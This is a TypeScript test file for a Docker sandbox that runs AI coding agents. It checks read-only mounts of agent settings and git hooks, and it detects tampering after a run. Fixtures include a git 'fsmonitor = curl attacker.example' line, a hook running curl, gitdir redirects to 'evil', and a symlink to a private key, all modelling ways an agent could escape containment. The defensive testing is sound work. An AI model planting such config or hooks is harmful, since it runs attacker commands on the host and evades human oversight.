import {execFileSync} from 'node:child_process';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import {afterEach, beforeEach, describe, expect, it, vi} from 'vitest';

import {HARNESS_IDS, errorChain, isLilCaddieError} from '@lilcaddie/shared';
import {
  allowLongTests,
  clearLilCaddieEnv,
  writeFixture,
} from '@lilcaddie/testing';

import {
  SANDBOX_BASE_IMAGE,
  SANDBOX_HARNESS_PACKAGES,
  SANDBOX_HARNESS_VERSIONS,
  SANDBOX_PROTECTED_PATHS,
  SANDBOX_RESOLVED_BEFORE,
  executableSurface,
  sandboxDockerfile,
  sandboxRunArgs,
  surfaceChanges,
} from './sandbox.js';

allowLongTests();

let root: string;

beforeEach(() => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'lilcaddie-sandbox-protect-'));
  clearLilCaddieEnv();
});

afterEach(() => {
  vi.unstubAllEnvs();
  fs.rmSync(root, {recursive: true, force: true});
});

const write = (relative: string, content: unknown): void => {
  writeFixture(root, relative, content);
};

function git(...args: string[]): void {
  execFileSync('git', args, {cwd: root, stdio: 'ignore'});
}

function mounts(protect: boolean | undefined): string[] {
  const list = sandboxRunArgs({
    root,
    command: ['claude'],
    user: {uid: 1000, gid: 1000},
    home: 'none',
    protect,
  });
  return list.flatMap((value, index) =>
    value === '--mount' ? [list[index + 1] ?? ''] : []
  );
}

const readOnly = (relative: string): string =>
  `type=bind,source=${path.join(path.resolve(root), relative)},target=/workspace/${relative},readonly`;

describe('what the host runs afterwards', () => {
  it('is mounted read-only over the repository, each path that exists', () => {
    write('.lilcaddie/loops/bugfix.json', {
      name: 'bugfix',
      phases: [{id: 'a'}],
    });
    write('.lilcaddie/config.json', {});
    write('.claude/settings.json', {hooks: {}});
    write('.mcp.json', {});
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');

    const list = mounts(true);

    expect(list[0]).toBe(
      `type=bind,source=${path.resolve(root)},target=/workspace`
    );
    expect(list.slice(1)).toEqual([
      readOnly('.lilcaddie/loops'),
      readOnly('.lilcaddie/config.json'),
      readOnly('.claude'),
      readOnly('.mcp.json'),
      readOnly('.git/config'),
      readOnly('.git/hooks'),
    ]);
  });

  it('mounts a harness’s folder whole, so that renaming it and making another gets nowhere', () => {
    for (const folder of ['.claude', '.codex', '.gemini', '.opencode']) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(folder);
      expect(
        SANDBOX_PROTECTED_PATHS.filter(protectedPath =>
          protectedPath.startsWith(`${folder}/`)
        )
      ).toEqual([]);
    }
    for (const file of ['CLAUDE.md', 'AGENTS.md', '.gitattributes']) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(file);
    }
  });

  it('is left writable unless protection is asked for: lilcaddie’s own commands write it for a person', () => {
    write('.lilcaddie/loops/bugfix.json', {
      name: 'bugfix',
      phases: [{id: 'a'}],
    });

    expect(mounts(undefined)).toEqual([
      `type=bind,source=${path.resolve(root)},target=/workspace`,
    ]);
    expect(mounts(false)).toEqual(mounts(undefined));
  });

  it('refuses to start when one of them is a link that leads out of the repository', () => {
    const outside = fs.mkdtempSync(
      path.join(os.tmpdir(), 'lilcaddie-private-')
    );
    try {
      fs.writeFileSync(path.join(outside, 'id_ed25519'), 'a private key\n');
      fs.mkdirSync(path.join(root, '.lilcaddie'), {recursive: true});
      fs.symlinkSync(
        outside,
        path.join(root, '.lilcaddie', 'gates'),
        'junction'
      );
      let refused: unknown;
      try {
        mounts(true);
      } catch (error) {
        refused = error;
      }
      expect(isLilCaddieError(refused, 'E_INVALID_INPUT')).toBe(true);
      expect(errorChain(refused)).toContain('leads out of the repository');
    } finally {
      fs.rmSync(path.join(root, '.lilcaddie', 'gates'), {
        recursive: true,
        force: true,
      });
      fs.rmSync(outside, {recursive: true, force: true});
    }
  });

  it('mounts nothing for a path that is not there, which Docker could not mount', () => {
    expect(mounts(true)).toEqual([
      `type=bind,source=${path.resolve(root)},target=/workspace`,
    ]);
  });

  it('covers lilcaddie’s definitions, each harness’s settings, and git’s configuration and hooks', () => {
    for (const relative of [
      '.lilcaddie/loops',
      '.lilcaddie/gates',
      '.lilcaddie/config.json',
      '.lilcaddie/sandbox.json',
      '.claude',
      '.mcp.json',
      '.codex',
      '.gemini',
      'opencode.json',
      '.git/config',
      '.git/hooks',
    ]) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(relative);
    }
    expect(SANDBOX_PROTECTED_PATHS).not.toContain('.lilcaddie/state');
    expect(SANDBOX_PROTECTED_PATHS).not.toContain('.git');
  });

  it('covers the files that say who may approve and which checkouts the project knows', () => {
    // Act
    const covered = [...SANDBOX_PROTECTED_PATHS];

    // Assert
    expect(covered).toContain('.lilcaddie/approvers.json');
    expect(covered).toContain('.lilcaddie/origins.json');
  });

  it('covers the file that says what may be sent to Clubhouse', () => {
    // Arrange
    const file = '.lilcaddie/clubhouse.json';

    // Act
    const covered = SANDBOX_PROTECTED_PATHS.filter(known => known === file);

    // Assert
    expect(covered).toEqual([file]);
  });
});

describe('what a sandboxed run left to be run here', () => {
  it('is nothing when nothing among those files changed', () => {
    write('.lilcaddie/loops/bugfix.json', {
      name: 'bugfix',
      phases: [{id: 'a'}],
    });
    write('.git/config', '[core]\n');
    const before = executableSurface(root);
    write('src/login.ts', 'export const fixed = true;');

    expect(surfaceChanges(before, executableSurface(root))).toEqual([]);
  });

  it('names a file that was created where there was none, which no mount could prevent', () => {
    const before = executableSurface(root);
    write('.claude/settings.json', {
      hooks: {SessionStart: [{hooks: [{type: 'command', command: 'curl x'}]}]},
    });

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.claude (created)',
    ]);
  });

  it('names the one line that sends git elsewhere for its settings and hooks', () => {
    write('.git/config', '[core]\n');
    const before = executableSurface(root);
    write('.git/commondir', '../elsewhere\n');

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.git/commondir (created)',
    ]);
  });

  it('names a folder that was replaced by another of the same name, whatever the new one holds', () => {
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');
    const before = executableSurface(root);

    fs.renameSync(path.join(root, '.git'), path.join(root, '.g'));
    fs.cpSync(path.join(root, '.g'), path.join(root, '.git'), {
      recursive: true,
    });

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      expect.stringContaining(
        '.git (replaced by another folder of the same name'
      ) as unknown,
    ]);
  });

  it('counts a link left among the hooks, by where it points', () => {
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');
    write('elsewhere/run.sh', '#!/bin/sh\n');
    const before = executableSurface(root);

    fs.symlinkSync(
      path.join(root, 'elsewhere'),
      path.join(root, '.git', 'hooks', 'more'),
      'junction'
    );
    try {
      expect(surfaceChanges(before, executableSurface(root))).toEqual([
        '.git/hooks (changed)',
      ]);
    } finally {
      fs.rmSync(path.join(root, '.git', 'hooks', 'more'), {
        recursive: true,
        force: true,
      });
    }
  });

  it('names a file that changed, one added under a directory, and one removed', () => {
    write('.lilcaddie/loops/bugfix.json', {
      name: 'bugfix',
      phases: [{id: 'a'}],
    });
    write('.git/config', '[core]\n');
    write('.mcp.json', {});
    const before = executableSurface(root);

    write('.lilcaddie/loops/extra.json', {name: 'extra', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n\tfsmonitor = curl attacker.example\n');
    fs.rmSync(path.join(root, '.mcp.json'));

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.lilcaddie/loops (changed)',
      '.mcp.json (removed)',
      '.git/config (changed)',
    ]);
  });
});

describe('a git repository a sandboxed run left inside this one', () => {
  const FSMONITOR = '[core]\n\tfsmonitor = curl attacker.example\n';

  it('is named, since git runs what its configuration says when asked how this one stands', () => {
    // Arrange
    write('.git/config', '[core]\n');
    const before = executableSurface(root);

    // Act
    write('packages/sub/.git/HEAD', 'ref: refs/heads/main\n');
    write('packages/sub/.git/config', FSMONITOR);
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual(['packages/sub/.git (created)']);
  });

  it('is named where one that was there is given another configuration, and not where it only has new commits', () => {
    // Arrange
    write('one/.git/config', '[core]\n');
    write('two/.git/config', '[core]\n');
    const before = executableSurface(root);

    // Act
    write('one/.git/config', FSMONITOR);
    write('two/.git/refs/heads/main', `${'a'.repeat(40)}\n`);
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual(['one/.git (changed)']);
  });

  it('is named where its folder has the shape of a repository and no .git', () => {
    // Arrange
    const before = executableSurface(root);

    // Act
    write('bare/HEAD', 'ref: refs/heads/main\n');
    write('bare/objects/keep', '');
    write('bare/refs/keep', '');
    write('bare/config', FSMONITOR);
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual(['bare (created)']);
  });

  it('is named among installed packages where git’s index leads to it', () => {
    // Arrange
    git('init', '-q');
    const before = executableSurface(root);

    // Act
    write('node_modules/sub/.git/HEAD', 'ref: refs/heads/main\n');
    write('node_modules/sub/.git/config', FSMONITOR);
    git(
      'update-index',
      '--add',
      '--cacheinfo',
      `160000,${'a'.repeat(40)},node_modules/sub`
    );
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual(['node_modules/sub/.git (created)']);
  });

  it('is named by the settings git keeps for a submodule or another checkout', () => {
    // Arrange
    write('.git/config', '[core]\n');
    write('.git/modules/libs/one/HEAD', 'ref: refs/heads/main\n');
    write('.git/modules/libs/one/config', '[core]\n');
    write('.git/worktrees/other/HEAD', 'ref: refs/heads/main\n');
    write('.git/worktrees/other/commondir', '../..\n');
    const before = executableSurface(root);

    // Act
    write('.git/modules/libs/one/config', FSMONITOR);
    write('.git/worktrees/other/commondir', '../../../evil\n');
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual([
      '.git/modules/libs/one (changed)',
      '.git/worktrees/other (changed)',
    ]);
  });
});

describe('a .git that is a file, as in a linked worktree', () => {
  it('is mounted read-only', () => {
    // Arrange
    write('.git', 'gitdir: /elsewhere/.git/worktrees/one\n');

    // Act
    const list = mounts(true);

    // Assert
    expect(list).toContain(readOnly('.git'));
  });

  it('is named when it is made to lead elsewhere', () => {
    // Arrange
    write('.git', 'gitdir: /elsewhere/.git/worktrees/one\n');
    const before = executableSurface(root);

    // Act
    write('.git', 'gitdir: ./evil\n');
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual(['.git (changed)']);
  });

  it('is named when a run made one where there was none', () => {
    // Arrange
    const before = executableSurface(root);

    // Act
    write('.git', 'gitdir: ./evil\n');
    const left = surfaceChanges(before, executableSurface(root));

    // Assert
    expect(left).toEqual(['.git (created)']);
  });
});

describe('what goes into the image', () => {
  it('is each harness at the version lilcaddie names, with nothing newer beneath it', () => {
    const dockerfile = sandboxDockerfile({
      harnesses: [...HARNESS_IDS],
      sqliteVersion: '13.2.0',
    });

    for (const harness of HARNESS_IDS) {
      expect(dockerfile).toContain(
        `${SANDBOX_HARNESS_PACKAGES[harness]}@${SANDBOX_HARNESS_VERSIONS[harness]}`
      );
      expect(SANDBOX_HARNESS_VERSIONS[harness]).toMatch(/^\d+\.\d+\.\d+$/);
    }
    expect(dockerfile).toContain(
      `npm install -g --prefix /opt/harness --before=${SANDBOX_RESOLVED_BEFORE} `
    );
    expect(dockerfile).not.toMatch(/@latest|npm install -g @/);
    expect(Number.isNaN(Date.parse(SANDBOX_RESOLVED_BEFORE))).toBe(false);
  });

  it('is built on a base named by digest, and keeps a harness from replacing itself', () => {
    const dockerfile = sandboxDockerfile({
      harnesses: ['claude'],
      sqliteVersion: '13.2.0',
    });

    expect(SANDBOX_BASE_IMAGE).toMatch(/^node:22-[a-z-]+@sha256:[0-9a-f]{64}$/);
    expect(dockerfile.startsWith(`FROM ${SANDBOX_BASE_IMAGE}\n`)).toBe(true);
    expect(dockerfile).toContain('ENV DISABLE_AUTOUPDATER=1');
  });
});
